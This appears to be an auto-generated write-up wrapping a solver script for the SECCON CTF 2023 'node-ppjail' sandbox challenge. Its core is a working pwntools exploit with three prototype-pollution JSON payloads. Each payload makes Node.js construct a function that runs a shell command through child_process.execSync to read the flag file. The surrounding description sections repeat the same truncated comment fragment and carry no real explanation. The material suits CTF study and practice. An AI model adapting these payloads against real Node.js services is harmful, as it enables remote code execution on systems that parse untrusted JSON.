# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9821155129301A20`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202309_SECCON_CTF_2023_Quals/sandbox/node-ppjail/solver/exploit.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202309_SECCON_CTF_2023_Quals/sandbox/node-ppjail/solver/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

# Solution 1: # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81 # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77 # Solution 2:

## Concept

# Solution 1: # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81 # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77 # Solution 2:

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous
- Node.js

## Tools

pwntools

## Phases

### analysis: Review the documented script

# Solution 1: # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81 # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77 # Solution 2:

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import os
import pwn
import json

io = pwn.remote(os.getenv("SECCON_HOST"), os.getenv("SECCON_PORT"))

command = "cat /flag-*.txt"

def solve1() -> str:
    # Solution 1:
    return json.dumps({
        "__proto__": {
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77
            "1": {
                "callback": {
                    "__custom__": True,
                    "type": "Function",
                    "args": [
                        f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"
                    ],
                },
            },
        },
    })

def solve2() -> str:
    # Solution 2:
    return json.dumps({
        "__proto__": {
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/util/inspect.js#L1064
            "circular": {
                "get": {
                    "__custom__": True,
                    "type": "Function",
                    "args": [
                        f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"
                    ],
                },
            },
            # ref. https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Error/cause
            "cause": 1,
        },
        # Cause an error
        "toString": {
            "caller": {},
        },
    })

def solve3() -> str:
    # Solution 3:
    return json.dumps({
        "__proto__": {
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/errors.js#L140
            "prepareStackTrace": {
                "__custom__": True,
                "type": "Function",
                "args": [
                    f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"
                ],

            },
        },
        # Cause an error
        "toString": {
            "caller": {},
        },
    })

input_str = solve1()
# input_str = solve2()
# input_str = solve3()

io.sendlineafter(b"Input your JSON: ", input_str.encode())
print(io.recvall().decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202309_SECCON_CTF_2023_Quals/sandbox/node-ppjail/solver/exploit.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202309_SECCON_CTF_2023_Quals/sandbox/node-ppjail/solver/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
